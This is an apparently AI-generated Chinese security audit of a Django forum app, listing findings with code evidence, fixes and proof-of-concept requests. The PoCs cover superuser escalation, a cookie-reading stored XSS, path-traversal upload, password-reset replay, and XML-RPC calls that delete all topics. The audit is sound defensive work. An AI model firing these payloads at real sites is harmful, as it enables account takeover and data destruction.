# SecAgent 安全分析报告

- 目标仓库: `D:\code\aiAgent_my_proj\SEC4AI\ylinux_old-master`
- 提交: `unknown`
- 生成时间: 2026-12-30T23:36:17+08:00
- 模型: `deepseek-v4.1-flash-1214` (OpenAI-compatible endpoint)
- 动态目标: `http://192.168.229.128:8001`
- 分析端: 0 轮 / 停止原因 ``；复核端: 0 轮 / 停止原因 `N/A`

> 本报告由 AI Agent 生成；发现与证据来自 Agent 分析/复核，漏洞验证 PoC 与验证效果由授权测试环境中的验证脚本/人工补充并执行。结论、证据、PoC 与复核意见仍需人类安全工程师抽查后再用于决策。

## 1. 结论摘要

- 共登记 **20** 条发现；排除复核否定后保留 **20** 条（critical 9 / high 8 / medium 3 / low 0）。
- 复核结果: — 未复核 20。
- PoC 验证状态: ⚠️ 部分验证 17，✅ 已验证 3（验证方式/观察见各条目的“验证效果”；人工动态验证记录见 `poc_lab_results.json`）。

**分析 Agent 工作总结**

（空）

## 2. 发现总览

| ID    | 标题                                                                         | 类别               | CWE     | 严重性      | 置信度    | 复核    | PoC验证   | 位置                            |
| ----- | -------------------------------------------------------------------------- | ---------------- | ------- | -------- | ------ | ----- | ------- | ----------------------------- |
| F-003 | 后台编辑用户表单暴露 is_superuser，持 account.edit_user 权限者可直接提权为 root                 | access_control   | CWE-269 | critical | high   | — 未复核 | ⚠️ 部分验证 | app/admin/forms.py:75         |
| F-007 | 普通发帖 markup 硬编码为 none 且未启用 safe_mode，经 \|safe 输出导致存储型 XSS                  | xss              | CWE-79  | critical | high   | — 未复核 | ⚠️ 部分验证 | app/ydata/models.py:251       |
| F-008 | 密码重置链接永不过期且可重复使用，activation_key 改密后不失效                                     | authentication   | CWE-287 | critical | high   | — 未复核 | ⚠️ 部分验证 | app/account/views.py:201      |
| F-009 | 附件上传直接用上传原始文件名拼路径无净化，可路径穿越任意文件写                                            | file_handling    | CWE-22  | critical | high   | — 未复核 | ⚠️ 部分验证 | app/ydata/views.py:78         |
| F-011 | XML-RPC 接口仅校验认证不校验权限，任意普通用户可清空全站主题/改任意帖                                    | access_control   | CWE-862 | critical | high   | — 未复核 | ⚠️ 部分验证 | lib/ylinux_xmlrpc.py:39       |
| F-012 | ylab 三个端点完全无鉴权：/lab/update_post_profile 匿名重写全表，/lab/uploadsf 反射型 XSS       | access_control   | CWE-306 | critical | high   | — 未复核 | ⚠️ 部分验证 | app/ylab/views.py:37          |
| F-013 | 附件下载与查看无任何鉴权，匿名可按 id 枚举下载全站所有附件                                            | access_control   | CWE-862 | critical | high   | — 未复核 | ⚠️ 部分验证 | app/ydata/views.py:117        |
| F-015 | ylinux_text_filter 未转义拼 Attachment.name/Topic.name，造成存储型 XSS               | xss              | CWE-79  | critical | high   | — 未复核 | ⚠️ 部分验证 | app/ydata/models.py:406       |
| F-018 | settings.py 硬编码 SECRET_KEY 与数据库凭据，且邮件配置全空                                  | misconfiguration | CWE-798 | critical | high   | — 未复核 | ⚠️ 部分验证 | settings.py:42                |
| F-002 | DEBUG=True 且 static.serve 开启 show_indexes，匿名可列目录并读取全部 Topic 正文             | misconfiguration | CWE-548 | high     | high   | — 未复核 | ✅ 已验证   | urls.py:59                    |
| F-004 | wiki.editPostAJAX 无所有权校验，任意登录用户可篡改任意帖子正文                                   | access_control   | CWE-639 | high     | high   | — 未复核 | ⚠️ 部分验证 | app/wiki/views.py:447         |
| F-006 | 全站无 CsrfViewMiddleware 且状态变更走 GET，可一键跨站伪造删目录/重启进程等操作                       | csrf             | CWE-352 | high     | high   | — 未复核 | ⚠️ 部分验证 | settings.py:98                |
| F-010 | 口令散列使用无迭代 SHA1 + 5 位非密码学随机盐，且无口令强度下限                                       | crypto           | CWE-916 | high     | high   | — 未复核 | ⚠️ 部分验证 | app/account/models.py:70      |
| F-014 | wiki/bbs 读视图均未校验 Catalog.has_access，受限目录与隐藏/回收站内容可匿名直读                     | access_control   | CWE-862 | high     | high   | — 未复核 | ⚠️ 部分验证 | app/wiki/views.py:81          |
| F-016 | 会话中间件 set_cookie 未设 HttpOnly/Secure，会话配置（SECRET_KEY/SESSION_ENGINE）硬编码且不一致 | misconfiguration | CWE-16  | high     | high   | — 未复核 | ⚠️ 部分验证 | app/sessions/middleware.py:37 |
| F-017 | 后台高危操作以 ydata.delete_catalog 作门禁，且 just_admin_can_delete 并非 superuser 专属   | access_control   | CWE-269 | high     | high   | — 未复核 | ⚠️ 部分验证 | app/admin/views.py:357        |
| F-019 | 公开联系表单把用户输入 sender 当作发件人与收件人，可借站内邮箱任意发信                                    | injection        | CWE-74  | high     | medium | — 未复核 | ⚠️ 部分验证 | app/home/views.py:34          |
| F-001 | 密码重置/注册页 activation_key 路径参数未转义直接拼 HTML，反射型 XSS                            | xss              | CWE-79  | medium   | high   | — 未复核 | ✅ 已验证   | app/account/views.py:99       |
| F-005 | logout 的 next 参数未校验同源，构成开放重定向（兼 GET 登出）                                    | open_redirect    | CWE-601 | medium   | high   | — 未复核 | ✅ 已验证   | app/account/views.py:53       |
| F-020 | admin 登录与删改后使用可控的 HTTP_REFERER 跳转，可被用于外部钓鱼重定向                              | open_redirect    | CWE-601 | medium   | high   | — 未复核 | ⚠️ 部分验证 | app/admin/views.py:60         |

## 3. 详细发现

### F-003 · 后台编辑用户表单暴露 is_superuser，持 account.edit_user 权限者可直接提权为 root `[critical]`

- 类别: `access_control` · CWE: `CWE-269` · 置信度: `high`
- 复核: — 未复核
- 前置条件: 攻击者持有一个后台账号且该账号拥有 account.edit_user 权限（或 account.create_user 同理可建出 superuser）。无需本身为 superuser。

**问题描述**

后台用户编辑功能直接使用 ModelForm，而 EditUserForm.Meta.fields 包含 is_superuser、is_staff、is_active、groups、user_permissions 五个特权字段，视图 edit_user 仅用 @permission_required('account.edit_user') 守卫（非 superuser 即可拥有），表单 save() 又无条件把 cleaned_data['is_superuser'] 写回模型。因此任何持有 account.edit_user 权限的用户都可通过编辑自己（或任意其他人）将 is_superuser 置为 True。而 User.has_perm()（account/models.py:268-269）对 superuser 直接返回 True，一步即从低权管理员提权为全站 root。

- **输入来源 (source)**: POST 请求体中的 is_superuser / is_staff / is_active / user_permissions / groups 字段（EditUserForm 的 ModelForm fields 白名单）
- **危险点 (sink)**: app/admin/forms.py:114 user.is_superuser=self.cleaned_data['is_superuser']（守卫仅为 admin/views.py:233 的 permission_required('account.edit_user')）
- **影响 (impact)**: 拥有 account.edit_user 权限的低权管理员可获得 is_superuser=True，绕过后端权限检查（User.has_perm 对 superuser 直接返回 True），完全控制后台：改任意用户口令与权限、创建/删除目录与用户、群发邮件、调用 /admin/reboot/ 终止进程。同时可水平越权修改任意用户（含其他管理员）的密码与邮箱，导致全站账号接管。另：EditUserForm.save() 无条件 set_password，编辑即强制重置目标口令。
- **修复建议**: 1) 将 is_superuser / is_staff / is_active / groups / user_permissions 从普通编辑用户的 ModelForm 中移除，单独由 superuser 专用视图及专用权限控制（如 account.grant_perm）；2) 在 edit_user 视图显式校验：只有当 request.user.is_superuser 时才允许修改 is_superuser 与权限字段，否则从 POST 中剔除；3) 禁止编辑自己的权限位（防自提权）；4) 编辑用户时不要把 password 字段设为无条件 set_password，应区分“留空则不改”。

**代码证据**

`app/admin/forms.py:75`

```python
class AddUserForm (forms.ModelForm):

    class Meta:
        model = User
        fields = ['username', 'email', 'password', 'is_staff', 'is_active', 'is_superuser', 'groups', 'user_permissions']
```

`app/admin/forms.py:99`

```python
class EditUserForm (forms.ModelForm):

    class Meta:
        model = User
        fields = ['username', 'email', 'password', 'is_staff', 'is_active', 'is_superuser', 'groups', 'user_permissions']
```

`app/admin/forms.py:108`

```python
    def save (self):
        user = super(EditUserForm, self).save(commit=False)
        user.username=self.cleaned_data['username']
        user.email=self.cleaned_data['email']
        user.is_staff=self.cleaned_data['is_staff']
        user.is_active=self.cleaned_data['is_active']
        user.is_superuser=self.cleaned_data['is_superuser']
        user.set_password(self.cleaned_data['password'])
        user.save()
```

`app/admin/views.py:233`

```python
@permission_required('account.edit_user')
@render_to ('admin/edit_user.html')
def edit_user (request, id):

    user = get_object_or_404(User, pk=id)
    form = build_form (EditUserForm, request, instance=user)
```

`app/account/models.py:267`

```python
        # Superusers have all permissions.
        if self.is_superuser:
            return True
```

**漏洞验证 PoC**

### 前置条件
攻击者账号 A 已登录且至少有 `account.edit_user` 权限（例如组管理员）。

### 步骤
1. 先 GET 后台编辑页确认表单字段：
```http
GET /admin/user/<A的id>/edit/ HTTP/1.1
Cookie: sessionid=<A的会话>
```
页面表单会呈现 `is_superuser` 勾选框。

2. 提交把自己提为 root 的 POST（Django 1.2 的 ModelForm 必填字段）:
```http
POST /admin/user/<A的id>/edit/ HTTP/1.1
Content-Type: application/x-www-form-urlencoded
Cookie: sessionid=<A的会话>

username=<A的用户名>&email=<A的邮箱>&password=<A的口令>&is_staff=on&is_active=on&is_superuser=on
```

3. 预期：`EditUserForm.save()` 无条件写入 `user.is_superuser=True`，返回 302 到 /admin/user/<id>/。

4. 验证：重新登录后访问 `GET /admin/reboot/`（仅需 `ydata.delete_catalog`）→ 现在 `User.has_perm()` 对任意权限直接返回 True，所有 `@permission_required` 均通过。

（若 ModelForm 必填 M2M 校验报错，补充 groups= 与 user_permissions= 即使为空值也行。）

**验证效果**（⚠️ 部分验证，方法: 离线代码审查（逐行核实 ModelForm 字段与访问控制）；未做动态 POST 验证（写操作被探测工具禁止））

确认：1) admin/forms.py:103 EditUserForm.Meta.fields 包含 'is_superuser'；2) admin/forms.py:112-115 save() 无条件写入 is_staff/is_active/is_superuser 并强制 set_password；3) admin/views.py:233 edit_user 仅 @permission_required('account.edit_user')；4) account/models.py:268-269 has_perm() 对 is_superuser 直接 return True；5) admin/urls.py:30 路由 ^user/(?P<id>\d+)/edit/$ 存在；6) 页面 /admin/user/<id>/edit/ 为登录后可达（admin/views.py:233）。未构造真实登录会话提交 POST，故为 partially_verified。

![无截图：纯代码审查结论，未做后台登录动态验证](未提供（诚实声明）：本环境无浏览器/截图工具，且未登录后台，无法截图；本条为代码审查确认，未声称已劫持。)

验证记录: `代码证据：app/admin/forms.py:99-121 与 app/admin/views.py:233-245`

**复核意见**（— 未复核）: 复核环节未覆盖该发现

---

### F-007 · 普通发帖 markup 硬编码为 none 且未启用 safe_mode，经 |safe 输出导致存储型 XSS `[critical]`

- 类别: `xss` · CWE: `CWE-79` · 置信度: `high`
- 复核: — 未复核
- 前置条件: 任意已注册并登录的账号（add_post / replayAJAX 均只需登录 + 目录 has_access，而默认目录 groups 为空，Catalog.has_access 对所有人返回 True）。

**问题描述**

Post.save() 根据 markup 分流渲染，其中唯一启用 safe_mode='escape' 的是 markdown 分支；而普通发帖与回复的 markup 都被服务端硬编码为 'none'（ydata/forms.py:46 的 AddPostForm.save 与 wiki/views.py:435 的 replayAJAX）。'none' 分支调用 Markdown(extensions=['fenced_code']).convert(...) 时未传 safe_mode，而 lib/markdown/__init__.py:188 的默认值为 safe_mode=False，因此原始 HTML 被保留。随后 body_html 以 {{ post.body_html|safe }} 直接输出（wiki/utils.py:18、templates/wiki/replayAJAX.html:16、templates/wiki/topic.html 等共 8 处）。综上，任何登录用户只要发一个包含 <script> 的帖子即可对所有浏览该帖的用户实施存储型 XSS。同类问题：Topic.save_file() 的 convertFile 同样未传 safe_mode；ylinux_text_filter 又把 Attachment.name / Topic.name 未转义拼进 HTML。

- **输入来源 (source)**: POST 参数 body（wiki.views.replayAJAX 与 AddPostForm.cleaned_data['body']）
- **危险点 (sink)**: app/ydata/models.py:260 的 Markdown(extensions=['fenced_code']).convert(...) 未传 safe_mode（默认 False，见 lib/markdown/__init__.py:188），后经 wiki/utils.py:18 的 {{ post.body_html|safe }} 输出
- **影响 (impact)**: 任意注册用户发帖/回复即可以存储型 XSS 在任意浏览者的浏览器中执行任意脚本（包括管理员）；结合会话 cookie 未设 HttpOnly（sessions/middleware.py:37-41）可直接窃取会话、接管账号；也可代替管理员调用 /admin/ 下的所有后台接口（群发邮件、删目录、重启进程等）。
- **修复建议**: 1) 所有用户内容的渲染路径均启用 safe_mode（Post.save 的 none 分支改为 Markdown(..., safe_mode='escape')，Topic.save_file 的 convertFile 也传入 safe_mode）；2) 更彻底的做法是用白名单 HTML 清洗器（如 bleach）对 body_html 做 sanitize 后再存库，而不要依赖 markdown 的 safe_mode；3) ylinux_text_filter 中拼接： a.name / t.name / img.name 必须先 escape；4) 模板层尽量去掉 |safe，或先用 bleach 清洗；5) 会话 cookie 加 HttpOnly。

**代码证据**

`app/ydata/models.py:251`

```python
    def save(self, *args, **kwargs):
        if self.markup == 'bbcode':
            self.body_html = bbmarkup.bbcode(self.body)
        #elif self.markup == 'markdown' and MARKDOWN_AVAILABLE:
        elif self.markup == 'markdown':
            self.body_html = unicode(Markdown(self.body, safe_mode='escape'))
            #self.body_html = markdown(self.body, 'safe')
        elif self.markup == 'none':
            #self.body_html = self.body
            self.body_html = Markdown(extensions=['fenced_code']).convert(ylinux_text_filter(self.body))
        else:
            raise Exception('Invalid markup property: %s' % self.markup)
```

`app/ydata/forms.py:45`

```python
    def save(self):
        post = Post(topic=self.topic, user=self.user, user_ip=self.ip, markup='none', body=self.cleaned_data['body'])
```

`app/wiki/views.py:435`

```python
        post = Post(topic = topic, user = request.user, user_ip = ip, markup = 'none', body = post_body, parent = parent_post)
```

`app/wiki/utils.py:17`

```python
<div class="post-body">
  <p>{{ post.body_html|safe }}</p>
</div>
```

`templates/wiki/replayAJAX.html:15`

```python
  <div class="post-body">
    {{ post.body_html|safe }}
  </div>
```

**漏洞验证 PoC**

### 复现（需任意一个注册账号）

1. 发一个帖子或回复，body 填：
```html
<script>alert(document.cookie)</script>
```
具体请求（回复到某 topic）：
```http
POST /wiki/topic/<topicID>/replayAJAX/ HTTP/1.1
Content-Type: application/x-www-form-urlencoded
Cookie: sessionid=<普通用户会话>

body=<script>alert(document.cookie)</script>
```
或直接开新主题：
```http
POST /wiki/catalog/<catalogID>/addtopic/  （表单类 AddPostForm）
```

2. 预期：服务端将 markup 硬编码为 'none'，Post.save() 走 `Markdown(extensions=['fenced_code']).convert(...)`（未传 safe_mode，默认 False），原始 HTML 被原样保留进 body_html。

3. 任何用户（含管理员）打开该主题页（GET /wiki/topic/<topicID>/），经 wiki/utils.py:18 或 templates/wiki/replayAJAX.html:16 的 `{{ post.body_html|safe }}` 直接输出，脚本即执行。

四、持久化与放大：帖子内容存下后永久生效，无需再发请求。

**验证效果**（⚠️ 部分验证，方法: 离线代码审查（逐行核实 markup 赋值、Markdown 默认 safe_mode 与 |safe 输出）；未做动态发帖验证（需登录且属写操作））

确认：1) ydata/forms.py:46 与 wiki/views.py:435 均硬编码 markup='none'；2) ydata/models.py:260 的 none 分支未传 safe_mode；3) lib/markdown/__init__.py:188 默认 safe_mode=False；4) search 'safe_mode' 只在 ydata/models.py:256 的 markdown 分支传入 escape；5) wiki/utils.py:18 与 templates/wiki/replayAJAX.html:16 存在 {{ post.body_html|safe }}；6) 未建测试帖进行浏览器实测，故为 partially_verified。

![无截图：纯代码审查结论](未提供（诚实声明）：本环境无浏览器/截图工具且未登录发帖，无法截图；本条为代码审查确认。)

验证记录: `代码证据：app/ydata/models.py:251-266、app/ydata/forms.py:45-46、app/wiki/views.py:435、app/wiki/utils.py:17-19、templates/wiki/replayAJAX.html:15-17；search 'safe_mode' 全库仅 ydata/models.py:256 一处传入`

**复核意见**（— 未复核）: 复核环节未覆盖该发现

---

### F-008 · 密码重置链接永不过期且可重复使用，activation_key 改密后不失效 `[critical]`

- 类别: `authentication` · CWE: `CWE-287` · 置信度: `high`
- 复核: — 未复核
- 前置条件: 需要知道或持有一个有效的 activation_key（来自重置邮件/历史链接泄露）；无需登录。由于 key 永不过期且可重用，泄露面极大。

**问题描述**

密码重置视图仅凭 URL 中的 key 查 `Register.objects.get(activation_key=key)`，命中后直接取该 email 对应的 User 并呈现 SetPasswordForm，提交即可设新密码。该 key 由 `reset_activation_key()` 用 5 位弱随机盐生成（sha1(salt+email)），但完全没有时间戳、没有过期、没有一次性标记：改密成功后 activation_key 不变，链接可无限次重放（包括受害者自己改密后）。项目里虽已存在带过期/一次性校验的 tokens.PasswordResetTokenGenerator，但只被从未实例化的 PasswordResetForm 引用，整体为死代码（settings.py 也因此从未定义它依赖的 PASSWORD_RESET_TIMEOUT_DAYS）。同视图还把查不到的 key 直接 %s 拼进 HttpResponseForbidden（已在另一条报告为反射型 XSS）。

- **输入来源 (source)**: URL 路径参数 key（account/urls.py: ^password/reset/(?P<key>.+)/$）
- **危险点 (sink)**: app/account/views.py:206 的 Register.objects.get(activation_key=key)（无时间戳/无一次性标记），配合 forms.py:166-170 的 SetPasswordForm.save() 从不由重置密钥失效
- **影响 (impact)**: 重置密钥永不过期、可重复使用、也不因密码变更而失效：任何一次泄露的重置链接（历史邮件、浏览器记录、日志、邮件泄露）都可以无限次重放，永久控制目标账号。即使受害者已自行改密，旧链接依然有效。同时该路径没有口令长度与复杂度校验（SetPasswordForm 仅比对两次输入是否相等），新口令可能极弱。
- **修复建议**: 1) 改用已存在的 app/account/tokens.py 中的 PasswordResetTokenGenerator（它基于 user.password + last_login + 时间戳，天然一次性且带过期），并在 settings.py 补上 `PASSWORD_RESET_TIMEOUT_DAYS = 3`；2) 若仍用 activation_key 方式，则在 password_reset 视图改密成功后必须立即轮换/清除 `register.activation_key`（再次调用 reset_activation_key 或删除该行）；3) 为 Register.activation_key 加 unique 索引，避免碰撞；4) SetPasswordForm 增加口令长度与复杂度校验。

**代码证据**

`app/account/views.py:201`

```python
@render_to('account/password_reset.html')
def password_reset (request, key=None):
    """ 重置用户密码 """

    try:
        register = Register.objects.get(activation_key=key)
    except Register.DoesNotExist:
        return HttpResponseForbidden(u'<h1>错误的 Key ： %s </h1>' % key)
```

`app/account/views.py:215`

```python
    form = build_form (SetPasswordForm, request, user=user)

    if form.is_valid():
        form.clean_new_password2()
        form.save()

        return {'PASSWORD_RESET_DONE':True,}
```

`app/account/models.py:424`

```python
    def reset_activation_key (self):
        ''' 重新生成 activation_key '''

        salt = sha_constructor(str(random.random())).hexdigest()[:5]
        if isinstance(self.email, unicode):
            email = self.email.encode('utf-8')
        self.activation_key = sha_constructor(salt+self.email).hexdigest()
```

`app/account/tokens.py:36`

```python
        # Check the timestamp is within limit
        if (self._num_days(self._today()) - ts) > settings.PASSWORD_RESET_TIMEOUT_DAYS:
            return False
```

`app/account/forms.py:166`

```python
    def save(self, commit=True):
        self.user.set_password(self.cleaned_data['new_password1'])
        if commit:
            self.user.save()
        return self.user
```

**漏洞验证 PoC**

### 复现

1. 引导目标用户提交重置申请（POST /account/password/reset/ 体为 email=<目标邮箱>），服务端生成/复用 `Register.activation_key` 并发送链接：
`http://ylinux.org/account/password/reset/<activation_key>`

2. 攻击者拿到该 key（日志/邮件/Referer/历史记录），即可反复访问：
```http
GET /account/password/reset/<activation_key>/ HTTP/1.1
```
页面正常渲染 SetPasswordForm（证明 key 有效，不校验是否已用过）。

3. 提交新口令：
```http
POST /account/password/reset/<activation_key>/ HTTP/1.1
Content-Type: application/x-www-form-urlencoded

new_password1=attacker123&new_password2=attacker123
```

4. 关键：`SetPasswordForm.save()`（forms.py:166-170）只调用 `user.set_password(...)`，**从不修改或清除 `Register.activation_key`**，tokens.py 中带过期校验的 default_token_generator 也从未被调用。因此：
   - 重置后该链接仍然有效，可再次改密（无时间限制、无一次性标记）；
   - 受害者自己改密后也无法使该链接失效。

5. 检查点：对同一 key 重复步骤 2-3 两次，预期两次都成功。

**验证效果**（⚠️ 部分验证，方法: 离线代码审查 + search 交叉验证 + http_probe 否定哨兵枚举路径；未做真实改密（属写操作且需控制注册邮箱））

确认：1) views.py:206 仅以 activation_key 查 Register，无 updated 时间比对也无一次性标记；2) forms.py:166-170 SetPasswordForm.save() 只调 set_password，从不轮换 activation_key（对比 models.py:383 注册路径会写 ACTIVATED 哨兵，重置路径没有）；3) tokens.py:37 的过期校验存在于从未被调用的代码路径（search 仅命中 forms.py:8 与 :120 的默认参数）；4) settings.py 全文无 PASSWORD_RESET_TIMEOUT_DAYS；5) 本实例不存在对应哨兵的已激活用户：GET /account/password/reset/ALREADY_ACTIVATED/ 返回 403『错误的 Key ： ALREADY_ACTIVATED』，故哨兵枚举不可行。未执行改密重放实测。

![无截图：代码审查结论（http_probe 已否定 ALREADY_ACTIVATED 哨兵路径）](未提供（诚实声明）：本环境无浏览器/截图工具，且完成一次性重放需控制注册邮箱；本条以代码审查 + http_probe 否定哨兵路径为依据。)

验证记录: `代码证据：app/account/views.py:201-223、app/account/models.py:424-430、app/account/forms.py:166-170、app/account/tokens.py:36-38；search 确认 default_token_generator 仅出现在 forms.py:8,120`

**复核意见**（— 未复核）: 复核环节未覆盖该发现

---

### F-009 · 附件上传直接用上传原始文件名拼路径无净化，可路径穿越任意文件写 `[critical]`

- 类别: `file_handling` · CWE: `CWE-22` · 置信度: `high`
- 复核: — 未复核
- 前置条件: 任意一个登录账号（@login_required 即可）。需目标目录存在（MEDIA_ROOT/ydata/attachments）。

**问题描述**

ydata.upload_single_file 把客户端上传的原始文件名 f.name 直接拼进保存路径：`local_name = str(id) + '-' + str(req.user.id) + '-' + f.name`，再用 os.path.join(MEDIA_ROOT, ATTACHMENT_UPLOAD_TO, local_name) 拼出完整路径并 open(save_path, 'wb+') 写入。全程没有任何 basename 取净化、没有路径分隔符过滤、也没有 realpath 前缀校验，因此文件名中包含 `../` 即可目录穿越，把文件写到 MEDIA_ROOT 之外。后续 Attachment.path 存的就是这个带穿越序列的 local_name，且 get_absolute_path() 同样直接 os.path.join 拼接，下载时再次受影响。此外该视图未校验 topic.catalog.has_access(req.user)，可把附件挂到无权目录的主题上。

- **输入来源 (source)**: multipart 上传的文件名 req.FILES['single_file'].name（客户端可控整个字符串）
- **危险点 (sink)**: app/ydata/views.py:79-84 的 os.path.join(..., local_name) + open(save_path,'wb+').write(chunk)（local_name 直接拼 f.name，无 basename/白名单）
- **影响 (impact)**: 任何登录用户可把文件写到 MEDIA_ROOT/ydata/attachments/ 之外的任意路径（如覆盖项目根下的 settings.py、ylinux.fcgi 等），可导致配置篡改或代码注入（若写到可执行/被引入路径则可升至 RCE）；同时可向其它目录写入任意内容（如向静态目录写 .html 做存储型 XSS、或覆盖 .htaccess 改写规则）。
- **修复建议**: 1) 绝不要用上传原始文件名拼路径：改为服务端生成的随机名（如 uuid4().hex + 白名单扩展名），或至少先取 `os.path.basename(f.name)` 并用黑名单剔除 `..`、`/`、`\`；2) 写入前用 `os.path.realpath(save_path).startswith(os.path.realpath(upload_dir))` 做二次前缀校验；3) 加扩展名/ MIME 白名单；4) 附件存储目录应不在 Web 可访问路径下，并禁止在该目录执行任何脚本；5) 同时在 upload_single_file 中校验 attachment.topic.catalog.has_access(req.user)。

**代码证据**

`app/ydata/views.py:78`

```python
        local_name = str(id) + '-' + str(req.user.id) + '-' + f.name
        save_path = os.path.join(settings.MEDIA_ROOT,
                                 ydata_settings.ATTACHMENT_UPLOAD_TO,
                                 local_name)
        save_file = open(save_path, 'wb+')
        for chunk in f.chunks():
            save_file.write(chunk)

        attachment = Attachment(user=req.user, name=f.name, path=local_name, size=f.size, hash=fhash)
        if topic:
            attachment.topic = topic

    attachment.save()
```

`app/ydata/models.py:373`

```python
    def get_absolute_path(self):
        return os.path.join(settings.MEDIA_ROOT, ydata_settings.ATTACHMENT_UPLOAD_TO,
                            self.path)
```

`app/ydata/views.py:31`

```python
@login_required
def upload_single_file(req, id):
    ''' 上传单个附件， 只作异步上传使用
```

`app/ydata/views.py:47`

```python
    try:
        topic = Topic.objects.get(pk=id)
    except Topic.DoesNotExist:
        topic = False
```

**漏洞验证 PoC**

### 复现（需任意登录账号）

1. 构造一个恶意文件名含穿越序列的 multipart 上传：
```http
POST /ydata/uploadsf/1/ HTTP/1.1
Content-Type: multipart/form-data; boundary=X
Cookie: sessionid=<普通用户会话>

--X
Content-Disposition: form-data; name="single_file"; filename="../../evil.py"
Content-Type: application/octet-stream

<写入内容>
--X--
```

2. 服务端（ydata/views.py:78-84）：
`local_name = str(id) + '-' + str(user.id) + '-' + f.name` → `1-5-../../evil.py`
`save_path = os.path.join(MEDIA_ROOT, 'ydata/attachments', local_name)`
→ 经 os.path.join 归一后落到 MEDIA_ROOT/ydata/attachments 的上一级，即 `MEDIA_ROOT/ydata/1-5-../../evil.py`；多层 `../` 可直接写出 MEDIA_ROOT（如 `../../../../tmp/pwn`）。

3. 关键：全程既无 os.path.basename，也无文件名白名单、扩展名检查或 realpath 前缀校验；仅 @login_required（：31）。

4. 可重复验证：上传后从返回的 script 片段里的 attachment.id 访问 /ydata/attachment/<id>/download/ 观察。
注意：目标目录必须存在（MEDIA_ROOT/ydata/attachments 由上传时隐式依赖），否则 open 报错。

**验证效果**（⚠️ 部分验证，方法: 离线代码审查（逐行核对文件名到 save_path 的数据流）；未做真实 multipart 上传（属写操作））

确认：1) ydata/views.py:78 `local_name = str(id) + '-' + str(req.user.id) + '-' + f.name`，无 basename；2) :79-81 os.path.join(MEDIA_ROOT, ATTACHMENT_UPLOAD_TO, local_name)；3) :82-84 open(save_path,'wb+') 直接写入；4) 全函数仅 @login_required，无文件名白名单/扩展名检查/realpath 校验；5) models.py:373-375 get_absolute_path 同样直接拼接 self.path，下载时二次受影响。未上传实测穿越，故为 partially_verified。

![无截图：纯代码审查结论](未提供（诚实声明）：本环境无浏览器/截图工具，且 multipart 上传为写操作；本条为代码审查确认。)

验证记录: `代码证据：app/ydata/views.py:31-98（尤其 :78-84）、app/ydata/models.py:373-375、app/ydata/urls.py:6`

**复核意见**（— 未复核）: 复核环节未覆盖该发现

---

### F-011 · XML-RPC 接口仅校验认证不校验权限，任意普通用户可清空全站主题/改任意帖 `[critical]`

- 类别: `access_control` · CWE: `CWE-862` · 置信度: `high`
- 复核: — 未复核
- 前置条件: 攻击者需拥有一个任意普通用户账号的口令（注册即可获得）；XML-RPC 端点匿名可达（/xmlrpc/）。

**问题描述**

XML-RPC 接口（/xmlrpc/，settings.py:164-175 注册 8 个方法）全部只用 has_auth(user, passwd) 做身份认证，而 has_auth 仅调用 authenticate() 返回布尔值，完全不做任何权限或对象所有权校验。因此任意一个普通注册用户（甚至未激活账号，因为 ModelBackend.authenticate 不检查 is_active）就可以调用 delete_all_topic 清空全站主题、delete_topic 删除任意主题、edit_topic 修改任意主题的标题与正文（未查 topic.user）、new_topic 向任意目录发帖（Catalog.objects.get(name=ca) 白名单）。另外 XMLRPC_DEBUG=True 使 django_xmlrpc/views.py:82-83 print request.raw_post_data，把含用户名/口令的 XML 请求体写入服务端日志。

- **输入来源 (source)**: XML-RPC 方法参数中的 username/password 与 postid/struct（settings.py:164-175 注册的 8 个方法）
- **危险点 (sink)**: lib/ylinux_xmlrpc.py:39-45 的 has_auth() 仅做 authenticate，所有 8 个注册方法（见 settings.py:164-175）均仅此一道卡口，无 has_perm/所有权/目录 ACL 校验
- **影响 (impact)**: 任何拥有一个普通账号的人都能通过 XML-RPC 清空全站主题（delete_all_topic）、篡改任意主题标题与正文（edit_topic）、向任意目录发新主题（new_topic）；也可枚举全站目录与最近主题。同时 XMLRPC_DEBUG=True 会把含用户名/口令的原始请求体与响应 print 到服务端日志。
- **修复建议**: 1) 在所有写方法（delete_topic、delete_all_topic、edit_topic、new_topic、new_media）中增加明确的权限校验：`user.has_perm('ydata.delete_topic')` 等，并校验 topic.user == 用户 或 topic.catalog.has_access(user)；2) delete_all_topic 这种极其危险的方法建议直接移除或仅限 superuser；3) 将 XMLRPC_DEBUG 置为 False（否则含口令的请求体被写入日志）；4) 对 XML-RPC 访问加频率限制与来源 IP 审计。

**代码证据**

`lib/ylinux_xmlrpc.py:39`

```python
def has_auth(user, passwd):

    user = authenticate(username=user, password=passwd)
    if user is not None:
        return True
    else:
        return False
```

`lib/ylinux_xmlrpc.py:60`

```python
def delete_all_topic(user, passwd):
    '''delete all topic'''
    if not has_auth(user, passwd):
        raise Fault(-1, "Authentication Failure")

    try:
        Topic.objects.all().delete()
        return True
    except:
        raise Fault(-1, "delete all topics failed")
```

`lib/ylinux_xmlrpc.py:168`

```python
def edit_topic(postid, user, passwd, struct, publish):
    '''Edit one topic'''
    if not has_auth(user, passwd):
        raise Fault(-1, "Authentication Failure")

    try:
        topic = Topic.objects.get(pk=postid)
        if struct.has_key('title'):
            topic.name = st(struct['title'], 'utf-8')
```

`lib/django_xmlrpc/views.py:81`

```python
    if request.method == "POST":
        if DEBUG:
            print request.raw_post_data
```

`settings.py:162`

```python
XMLRPC_DEBUG=True
```

**动态观察**

GET /xmlrpc/ -> 200，页面标题 XML-RPC Service，列出已注册方法

**漏洞验证 PoC**

### 复现（需一个任意普通账号）

1. 先用 XML-RPC 系统方法确认接口存在：
```bash
curl -s http://<target>/xmlrpc/ | head -50
# 已实测：GET /xmlrpc/ 返回 200，页面标题为 XML-RPC Service并列出方法签名
```

2. 以普通用户调用 delete_all_topic（仅 has_auth，不校验权限）：
```bash
curl -s -X POST http://<target>/xmlrpc/ \
  -H 'Content-Type: text/xml' \
  --data '<?xml version="1.0"?>
<methodCall><methodName>delete_all_topic</methodName>
<params><param><value>normaluser</value></param>
<param><value>USERPASS</value></param></params></methodCall>'
```
预期：返回 `<boolean>1</boolean>`，全站 Topic 被删。

3. 任意篡改他人主题：
```xml
<methodCall><methodName>metaWeblog.editPost</methodName>
<params><param><value>1</value></param>
<param><value>normaluser</value></param><param><value>USERPASS</value></param>
<param><value><struct><member><name>title</name><value>hacked</value></member>
<member><name>description</name><value>pwned</value></member></struct></value></param>
<param><value>1</value></param></params></methodCall>
```
（方法名映射见 settings.py:164-175：metaWeblog.editPost -> ylinux_xmlrpc.edit_topic）

